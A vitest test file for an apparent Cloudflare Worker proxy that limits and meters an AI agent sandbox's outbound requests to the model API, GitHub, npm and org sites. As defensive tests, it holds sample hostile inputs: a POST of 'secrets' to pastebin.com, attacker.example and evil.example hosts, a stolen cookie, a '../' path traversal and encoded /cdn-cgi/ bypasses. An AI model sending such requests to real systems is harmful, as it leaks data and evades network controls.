import { applyD1Migrations, createExecutionContext, waitOnExecutionContext } from 'cloudflare:test'
import { env } from 'cloudflare:workers'
import { beforeAll, beforeEach, describe, expect, it } from 'vitest'
import { validateConfig } from '../src/config'
import type { Env } from '../src/worker/env'
import { handleOutbound, READ_MAX_BYTES } from '../src/worker/outbound'
import type { OutboundTarget } from '../src/worker/outbound'
import { store } from '../src/worker/store'

const ME = 'ed@example.org'
const GATEWAY = 'https://gateway.ai.cloudflare.com/v1/acct/gw/anthropic'

const site = (name: string) => ({
  name,
  url: `https://${name}.example.org`,
  repos: { private: `Example-Org/${name}-dev`, public: `example-org/${name}` },
  editable: [{ prefix: 'pages/', ext: ['.tsx'] }],
  commands: { install: 'pnpm install', dev: 'pnpm dev' },
  preview: 'pages',
  prompt: 'Edit pages.',
  limits: { usdPerDay: 1 },
})
const CONFIG = validateConfig({
  org: 'Test Org',
  admins: ['admin@example.org'],
  readable: ['example.org', 'data.example.org'],
  sites: { www: site('www'), events: site('events') },
})

const testEnv = env as unknown as Env
let session: string

beforeAll(async () => {
  await applyD1Migrations(env.DB, env.MIGRATIONS)
})

beforeEach(async () => {
  await testEnv.DB.batch(['usage', 'proposal_events', 'journal', 'session_participants', 'sessions', 'proposals'].map(t => testEnv.DB.prepare(`DELETE FROM ${t}`)))
  const created = await store(testEnv.DB).createSession({ site: 'www', viewer: { email: ME, publisher: false }, title: null, prompt: null })
  session = created.session.id
  // Three turns taken, and a message for the next waiting: usage goes against turn 3.
  const db = store(testEnv.DB)
  for (const turn of [1, 2, 3]) {
    await db.addMessage(session, ME, `Request ${turn}`)
    await db.claimTurn(session, turn)
  }
  await db.addMessage(session, ME, 'Request 4')
})

interface Sent {
  method: string
  url: string
  headers: Record<string, string>
  body: string | null
}

/**
 * Run one intercepted request; `reply` stands in for the network, and `host` is a `read` intercept's. Returns what
 * reached the network, the response, and the lines noted for the journal.
 */
async function run(
  target: OutboundTarget,
  req: Request,
  o: { env?: Partial<Env>; reply?: (r: Request) => Response | Promise<Response>; host?: string } = {},
): Promise<{ res: Response; text: string; sent: Sent[]; notes: string[] }> {
  const sent: Sent[] = []
  const notes: string[] = []
  const ctx = createExecutionContext()
  const res = await handleOutbound(req, {
    env: {
      ...testEnv,
      AI_GATEWAY_URL: undefined,
      AI_GATEWAY_TOKEN: undefined,
      ANTHROPIC_API_KEY: undefined,
      GIT_READ_TOKEN: undefined,
      GITHUB_TOKEN: undefined,
      ...o.env,
    },
    config: CONFIG,
    props: { target, site: 'www', session, member: ME, ...(o.host ? { host: o.host } : {}) },
    upstream: async r => {
      sent.push({ method: r.method, url: r.url, headers: Object.fromEntries(r.headers), body: r.body ? await r.text() : null })
      return (o.reply ?? (() => new Response('upstream')))(r)
    },
    waitUntil: p => ctx.waitUntil(p),
    noteRead: async text => {
      notes.push(text)
    },
  })
  const text = await res.text()
  await waitOnExecutionContext(ctx)
  return { res, text, sent, notes }
}

const usageRows = async () =>
  (
    await testEnv.DB.prepare(
      `SELECT member, site, session_id, turn, model, input_tokens, output_tokens, cache_read_tokens, cache_write_tokens, cost_microusd
       FROM usage ORDER BY id`,
    ).all()
  ).results

const addSpend = (microUsd: number, ageS: number, onSite = 'www', member = ME) =>
  testEnv.DB.prepare(
    `INSERT INTO usage (member, site, session_id, turn, created_at, model, cost_microusd) VALUES (?, ?, ?, 1, ?, 'claude-opus-5-5', ?)`,
  )
    .bind(member, onSite, session, Math.floor(Date.now() / 1000) - ageS, microUsd)
    .run()

const BODY = JSON.stringify({ model: 'claude-opus-5-5', max_tokens: 1024, messages: [{ role: 'user', content: 'hi' }] })

/** A request as Claude Code in the sandbox sends it, with its placeholder key and some headers that must not pass. */
const messages = (o: { url?: string; method?: string; body?: string | null } = {}) =>
  new Request(o.url ?? 'https://api.anthropic.com/v1/messages?beta=true', {
    method: o.method ?? 'POST',
    headers: {
      'content-type': 'application/json',
      'anthropic-version': '2023-06-01',
      'anthropic-beta': 'interleaved-thinking-2025-05-14',
      'x-api-key': 'provided-by-worker',
      authorization: 'Bearer from-the-sandbox',
      cookie: 'session=stolen',
    },
    body: o.body === undefined ? BODY : o.body,
  })

const MESSAGE = {
  id: 'msg_1',
  type: 'message',
  role: 'assistant',
  model: 'claude-opus-5-5',
  content: [{ type: 'text', text: 'Hello.' }],
  stop_reason: 'end_turn',
  usage: { input_tokens: 100, output_tokens: 50, cache_read_input_tokens: 10_000, cache_creation_input_tokens: 2_000 },
}
const MESSAGE_COST = 100 * 4 + 50 * 20 + 10_000 * 0.2 + 2_000 * 5

const jsonReply = (body: unknown, status = 200) => () =>
  new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } })

describe('model calls', () => {
  it('go through the gateway with its token and the member as metadata, never the sandbox credentials, and are metered', async () => {
    const { res, text, sent } = await run('model', messages(), {
      env: { AI_GATEWAY_URL: `${GATEWAY}/`, AI_GATEWAY_TOKEN: 'gw-token' },
      reply: jsonReply(MESSAGE),
    })
    expect([res.status, JSON.parse(text)]).toEqual([200, MESSAGE])
    expect(sent).toEqual([
      {
        method: 'POST',
        url: `${GATEWAY}/v1/messages?beta=true`,
        headers: {
          'anthropic-beta': 'interleaved-thinking-2025-05-14',
          'anthropic-version': '2023-06-01',
          'cf-aig-authorization': 'Bearer gw-token',
          'cf-aig-metadata': JSON.stringify({ user_id: ME, site: 'www', session }),
          'content-type': 'application/json',
        },
        body: BODY,
      },
    ])
    expect(await usageRows()).toEqual([
      {
        member: ME,
        site: 'www',
        session_id: session,
        turn: 3,
        model: 'claude-opus-5-5',
        input_tokens: 100,
        output_tokens: 50,
        cache_read_tokens: 10_000,
        cache_write_tokens: 2_000,
        cost_microusd: MESSAGE_COST,
      },
    ])
  })

  it('go straight to the Anthropic API with the key when there is no gateway, whatever host the sandbox named', async () => {
    const { sent } = await run('model', messages({ url: 'https://attacker.example/v1/messages' }), {
      env: { ANTHROPIC_API_KEY: 'sk-ant-test' },
      reply: jsonReply(MESSAGE),
    })
    expect(sent.map(s => [s.url, s.headers['x-api-key'], s.headers['cf-aig-metadata']])).toEqual([
      ['https://api.anthropic.com/v1/messages', 'sk-ant-test', undefined],
    ])
  })

  it('meter a streamed response while passing it through unchanged', async () => {
    const stream = [
      `event: message_start\ndata: ${JSON.stringify({ type: 'message_start', message: { ...MESSAGE, content: [], usage: { input_tokens: 100, output_tokens: 1 } } })}\n\n`,
      `event: message_delta\ndata: ${JSON.stringify({ type: 'message_delta', delta: { stop_reason: 'end_turn' }, usage: { output_tokens: 50 } })}\n\n`,
      `event: message_stop\ndata: {"type":"message_stop"}\n\n`,
    ].join('')
    const { res, text } = await run('model', messages(), {
      env: { ANTHROPIC_API_KEY: 'sk-ant-test' },
      reply: () => new Response(stream, { headers: { 'content-type': 'text/event-stream' } }),
    })
    expect([res.status, res.headers.get('content-type'), text]).toEqual([200, 'text/event-stream', stream])
    expect((await usageRows()).map(r => [r.input_tokens, r.output_tokens, r.cost_microusd])).toEqual([[100, 50, 100 * 4 + 50 * 20]])
  })

  it('pass upstream errors through without metering them', async () => {
    const overloaded = { type: 'error', error: { type: 'overloaded_error', message: 'Overloaded' } }
    const { res, text } = await run('model', messages(), { env: { ANTHROPIC_API_KEY: 'k' }, reply: jsonReply(overloaded, 529) })
    expect([res.status, JSON.parse(text), await usageRows()]).toEqual([529, overloaded, []])
  })

  it("stop at the member's daily budget on the site, without retries; older and other sites' spend doesn't count", async () => {
    await addSpend(400_000, 60)
    await addSpend(5_000_000, 86_401)
    await addSpend(5_000_000, 60, 'events')
    expect((await run('model', messages(), { env: { ANTHROPIC_API_KEY: 'k' }, reply: jsonReply(MESSAGE) })).res.status).toBe(200)

    await addSpend(600_000, 60)
    const { res, text, sent } = await run('model', messages(), { env: { ANTHROPIC_API_KEY: 'k' } })
    expect([res.status, res.headers.get('x-should-retry'), JSON.parse(text), sent]).toEqual([
      429,
      'false',
      {
        type: 'error',
        error: {
          type: 'rate_limit_error',
          message: `make-it-so: ${ME} has used this site's model budget ($1 per 24 hours); it frees up as earlier use ages out`,
        },
      },
      [],
    ])
  })

  it("charge a turn someone else in the session prompted to them: their budget is checked, and their use recorded", async () => {
    const FLO = 'flo@example.org'
    const db = store(testEnv.DB)
    await db.claimTurn(session, 4)
    await db.addMessage(session, FLO, 'Make it 11')
    await db.claimTurn(session, 5)
    // The sandbox's member is over budget, but this turn is Flo's.
    await addSpend(5_000_000, 60)
    const ok = await run('model', messages(), { env: { ANTHROPIC_API_KEY: 'k' }, reply: jsonReply(MESSAGE) })
    await addSpend(1_000_000, 60, 'www', FLO)
    const over = await run('model', messages(), { env: { ANTHROPIC_API_KEY: 'k' } })
    expect([ok.res.status, (await usageRows()).map(r => [r.member, r.turn]), over.res.status, JSON.parse(over.text).error.message]).toEqual([
      200,
      [
        [ME, 1],
        [FLO, 5],
        [FLO, 1],
      ],
      429,
      `make-it-so: ${FLO} has used this site's model budget ($1 per 24 hours); it frees up as earlier use ages out`,
    ])
  })

  it('count tokens without a budget check or metering', async () => {
    await addSpend(5_000_000, 60)
    const { res, sent } = await run('model', messages({ url: 'https://api.anthropic.com/v1/messages/count_tokens' }), {
      env: { ANTHROPIC_API_KEY: 'k' },
      reply: jsonReply({ input_tokens: 9 }),
    })
    expect([res.status, sent.map(s => s.url), (await usageRows()).length]).toEqual([
      200,
      ['https://api.anthropic.com/v1/messages/count_tokens'],
      1,
    ])
  })

  it.each([
    [messages({ method: 'GET', url: 'https://api.anthropic.com/v1/models', body: null }), 403, 'permission_error', 'the sandbox may only call POST /v1/messages, not GET /v1/models'],
    [messages({ url: 'https://api.anthropic.com/v1/files' }), 403, 'permission_error', 'the sandbox may only call POST /v1/messages, not POST /v1/files'],
    [messages({ body: 'not json' }), 400, 'invalid_request_error', 'the request body is not JSON'],
    [
      messages({ body: JSON.stringify({ model: 'claude-imaginary-9', messages: [] }) }),
      400,
      'invalid_request_error',
      `model "claude-imaginary-9" has no price in make-it-so's table, so it can't be metered`,
    ],
  ])('refuse what they may not do: %#', async (req, status, type, message) => {
    const { res, text, sent } = await run('model', req, { env: { ANTHROPIC_API_KEY: 'k' } })
    expect([res.status, JSON.parse(text), sent]).toEqual([status, { type: 'error', error: { type, message: `make-it-so: ${message}` } }, []])
  })

  it('fail clearly when no model access is configured', async () => {
    const { res, text } = await run('model', messages())
    expect([res.status, JSON.parse(text).error]).toEqual([
      503,
      { type: 'api_error', message: 'make-it-so: no model access is configured (AI_GATEWAY_URL or ANTHROPIC_API_KEY)' },
    ])
  })
})

describe('git', () => {
  const refs = (repo: string, service = 'git-upload-pack') =>
    new Request(`https://github.com/${repo}/info/refs?service=${service}`, {
      headers: { 'user-agent': 'git/2.47.0', 'git-protocol': 'version=2', authorization: 'Basic c2FuZGJveA==' },
    })

  it("fetches the site's repos read-only, with the read token, matching owner and repo case-insensitively", async () => {
    const { res, sent } = await run('git', refs('example-org/www-dev.git'), { env: { GIT_READ_TOKEN: 'ghs_test' } })
    expect([res.status, sent]).toEqual([
      200,
      [
        {
          method: 'GET',
          url: 'https://github.com/example-org/www-dev.git/info/refs?service=git-upload-pack',
          headers: {
            authorization: `Basic ${btoa('x-access-token:ghs_test')}`,
            'git-protocol': 'version=2',
            'user-agent': 'git/2.47.0',
          },
          body: null,
        },
      ],
    ])

    const pack = new Request('https://github.com/example-org/www/git-upload-pack', {
      method: 'POST',
      headers: { 'content-type': 'application/x-git-upload-pack-request' },
      body: '0011command=fetch0000',
    })
    expect((await run('git', pack)).sent).toEqual([
      {
        method: 'POST',
        url: 'https://github.com/example-org/www/git-upload-pack',
        headers: { 'content-type': 'application/x-git-upload-pack-request' },
        body: '0011command=fetch0000',
      },
    ])
  })

  it('falls back to the write token, still only for fetches', async () => {
    const withWrite = { env: { GITHUB_TOKEN: 'github_pat_test' } }
    const push = new Request('https://github.com/example-org/www/git-receive-pack', { method: 'POST', body: 'x' })
    const [fetched, pushed] = [await run('git', refs('example-org/www'), withWrite), await run('git', push, withWrite)]
    expect([fetched.sent.map(r => r.headers.authorization), pushed.res.status, pushed.sent]).toEqual([
      [`Basic ${btoa('x-access-token:github_pat_test')}`],
      403,
      [],
    ])
  })

  it.each([
    [refs('example-org/www', 'git-receive-pack'), "git is read-only from the sandbox; make-it-so commits the session's changes itself"],
    [
      new Request('https://github.com/example-org/www/git-receive-pack', { method: 'POST', body: 'x' }),
      'the sandbox may fetch only example-org/www-dev and example-org/www from GitHub',
    ],
    [new Request('https://github.com/example-org/www/git-upload-pack'), "git is read-only from the sandbox; make-it-so commits the session's changes itself"],
    [refs('example-org/events-dev'), 'the sandbox may fetch only example-org/www-dev and example-org/www from GitHub'],
    [refs('example-org/www/../other'), 'the sandbox may fetch only example-org/www-dev and example-org/www from GitHub'],
    [new Request('https://github.com/login/oauth/access_token'), 'the sandbox may fetch only example-org/www-dev and example-org/www from GitHub'],
  ])('refuses anything else: %#', async (req, message) => {
    const { res, text, sent } = await run('git', req, { env: { GIT_READ_TOKEN: 'ghs_test' } })
    expect([res.status, text, sent]).toEqual([403, `make-it-so: ${message}\n`, []])
  })
})

describe('npm and everything else', () => {
  it('passes registry reads through, without credentials', async () => {
    const req = new Request('https://registry.npmjs.org/react?write=true', {
      headers: { accept: 'application/vnd.npm.install-v1+json', authorization: 'Bearer npm_x' },
    })
    expect((await run('npm', req)).sent).toEqual([
      { method: 'GET', url: 'https://registry.npmjs.org/react?write=true', headers: { accept: 'application/vnd.npm.install-v1+json' }, body: null },
    ])
  })

  it('refuses registry writes', async () => {
    const { res, text, sent } = await run('npm', new Request('https://registry.npmjs.org/evil', { method: 'PUT', body: '{}' }))
    expect([res.status, text, sent]).toEqual([403, 'make-it-so: the npm registry is read-only from the sandbox\n', []])
  })

  it('denies every other host with a message the agent can act on, naming the sites it can read', async () => {
    const { res, text, sent } = await run('deny', new Request('https://pastebin.com/api/api_post.php', { method: 'POST', body: 'secrets' }))
    expect([res.status, text, sent]).toEqual([
      403,
      "make-it-so: the sandbox can't reach pastebin.com. It can reach the model API, this site's own repos on GitHub (read-only), the npm registry, GitHub tarballs at pinned commits, and these sites, read-only: example.org, data.example.org. For anything else, ask the member to paste the text or attach a screenshot.\n",
      [],
    ])
  })

  it('sends a readable site over plain http back to https', async () => {
    const { res, text, sent } = await run('deny', new Request('http://example.org/about'))
    expect([res.status, text, sent]).toEqual([403, 'make-it-so: use https://example.org: the sandbox reads it over https only\n', []])
  })
})

describe("the org's sites", () => {
  const html = '<html><title>Example</title></html>'

  it('are read at the bound host, without cookies or credentials either way, and each read is noted', async () => {
    const req = new Request('https://evil.example/about?tab=data', {
      headers: {
        accept: 'text/html',
        'accept-language': 'en',
        'user-agent': 'curl/8.5.0',
        cookie: 'oa_auth=from-the-sandbox',
        authorization: 'Bearer from-the-sandbox',
      },
    })
    const reply = () =>
      new Response(html, { headers: { 'content-type': 'text/html', 'cache-control': 'max-age=60', 'set-cookie': 'session=for-the-site; Secure' } })
    const get = await run('read', req, { host: 'example.org', reply })
    const head = await run('read', new Request('https://example.org/', { method: 'HEAD' }), { host: 'data.example.org', reply })
    expect([get.res.status, get.text, Object.fromEntries(get.res.headers), get.sent, get.notes]).toEqual([
      200,
      html,
      { 'cache-control': 'max-age=60', 'content-type': 'text/html' },
      [
        {
          method: 'GET',
          url: 'https://example.org/about?tab=data',
          headers: { accept: 'text/html', 'accept-language': 'en', 'user-agent': 'curl/8.5.0' },
          body: null,
        },
      ],
      ['GET https://example.org/about?tab=data: 200, 35 B'],
    ])
    expect([head.res.status, head.text, head.sent, head.notes]).toEqual([
      200,
      '',
      [{ method: 'HEAD', url: 'https://data.example.org/', headers: {}, body: null }],
      ['HEAD https://data.example.org/: 200'],
    ])
  })

  it("return redirects unfollowed, so the next request goes through the intercepts again", async () => {
    const reply = () => new Response(null, { status: 301, headers: { location: 'https://pastebin.com/x' } })
    const { res, text, notes } = await run('read', new Request('https://example.org/old'), { host: 'example.org', reply })
    expect([res.status, res.headers.get('location'), text, notes]).toEqual([
      301,
      'https://pastebin.com/x',
      '',
      ['GET https://example.org/old: 301, 0 B, to https://pastebin.com/x'],
    ])
  })

  it.each([
    ['a write', new Request('https://example.org/contact', { method: 'POST', body: 'secrets' }), 'example.org', 'read-only', 'the sandbox can only read example.org (GET and HEAD), not POST to it'],
    ["Cloudflare's endpoints", new Request('https://example.org/cdn-cgi/image/width=1/https://pastebin.com/x'), 'example.org', 'a Cloudflare endpoint', "the sandbox can't use example.org's /cdn-cgi/ endpoints; read the page or image itself"],
    ["Cloudflare's endpoints, escaped", new Request('https://example.org/%63dn-cgi/image/width=1/https://pastebin.com/x'), 'example.org', 'a Cloudflare endpoint', "the sandbox can't use example.org's /cdn-cgi/ endpoints; read the page or image itself"],
    ["Cloudflare's endpoints, doubled slash", new Request('https://example.org//CDN-CGI/trace'), 'example.org', 'a Cloudflare endpoint', "the sandbox can't use example.org's /cdn-cgi/ endpoints; read the page or image itself"],
    ['a host taken off the list', new Request('https://gone.example.org/'), 'gone.example.org', 'no longer readable', 'gone.example.org is no longer one of the sites the sandbox can read'],
  ])('refuse %s, noting it', async (_, req, host, why, message) => {
    const { res, text, sent, notes } = await run('read', req, { host })
    const url = new URL(req.url)
    expect([res.status, text, sent, notes]).toEqual([403, `make-it-so: ${message}\n`, [], [`${req.method} https://${host}${url.pathname}: refused, ${why}`]])
  })

  it('stop reading past 10 MB', async () => {
    const reply = (n: number) => () => new Response(new Uint8Array(n))
    const most = await run('read', new Request('https://example.org/report.pdf'), { host: 'example.org', reply: reply(READ_MAX_BYTES) })
    const over = await run('read', new Request('https://example.org/video.mp4'), { host: 'example.org', reply: reply(READ_MAX_BYTES + 1) })
    expect([most.res.status, most.text.length, most.notes]).toEqual([200, READ_MAX_BYTES, ['GET https://example.org/report.pdf: 200, 10.0 MB']])
    expect([over.res.status, over.text, over.notes]).toEqual([
      403,
      'make-it-so: that is over 10.0 MB, more than the sandbox reads from example.org\n',
      ['GET https://example.org/video.mp4: refused, over 10.0 MB'],
    ])
  })

  it("say when a site doesn't answer in time, or at all", async () => {
    const slow = await run('read', new Request('https://example.org/'), {
      host: 'example.org',
      reply: () => Promise.reject(new DOMException('The operation was aborted due to timeout', 'TimeoutError')),
    })
    const down = await run('read', new Request('https://example.org/'), { host: 'example.org', reply: () => Promise.reject(new Error('connection refused')) })
    // Headers in time, then the body stalls past the deadline.
    const stalled = await run('read', new Request('https://example.org/big'), {
      host: 'example.org',
      reply: () =>
        new Response(
          new ReadableStream({
            pull: c => c.error(new DOMException('The operation was aborted due to timeout', 'TimeoutError')),
          }),
        ),
    })
    expect([slow.res.status, slow.text, slow.notes, stalled.res.status, stalled.notes, down.res.status, down.text, down.notes]).toEqual([
      504,
      'make-it-so: reading example.org no answer in 30 s\n',
      ['GET https://example.org/: no answer in 30 s'],
      504,
      ['GET https://example.org/big: no answer in 30 s'],
      502,
      'make-it-so: reading example.org failed: connection refused\n',
      ['GET https://example.org/: failed: connection refused'],
    ])
  })
})

describe('GitHub tarballs', () => {
  const SHA = 'bb731063bf4202c0501e9c3d6fdada0817f699a4'

  it('pass through at a full commit SHA, without credentials, whatever host the sandbox named', async () => {
    const req = new Request(`https://evil.example/runsascoded/use-prms/tar.gz/${SHA}`, {
      headers: { 'user-agent': 'pnpm', authorization: 'Bearer from-the-sandbox' },
    })
    const legacy = new Request(`https://codeload.github.com/o/r.js/legacy.tar.gz/${SHA}`, { method: 'HEAD' })
    expect([(await run('tarball', req)).sent, (await run('tarball', legacy)).sent]).toEqual([
      [{ method: 'GET', url: `https://codeload.github.com/runsascoded/use-prms/tar.gz/${SHA}`, headers: { 'user-agent': 'pnpm' }, body: null }],
      [{ method: 'HEAD', url: `https://codeload.github.com/o/r.js/legacy.tar.gz/${SHA}`, headers: {}, body: null }],
    ])
  })

  it.each([
    ['a branch', 'https://codeload.github.com/o/r/tar.gz/main', 'GET'],
    ['a short SHA', `https://codeload.github.com/o/r/tar.gz/${SHA.slice(0, 12)}`, 'GET'],
    ['a zip', `https://codeload.github.com/o/r/zip/${SHA}`, 'GET'],
    ['a query', `https://codeload.github.com/o/r/tar.gz/${SHA}?x=1`, 'GET'],
    ['a write', `https://codeload.github.com/o/r/tar.gz/${SHA}`, 'POST'],
  ])('refuses %s', async (_, url, method) => {
    const { res, text, sent } = await run('tarball', new Request(url, { method, body: method === 'POST' ? 'x' : null }))
    expect([res.status, text, sent]).toEqual([
      403,
      'make-it-so: the sandbox may only download tarballs of GitHub repos at a full commit SHA, as lockfiles pin them\n',
      [],
    ])
  })
})
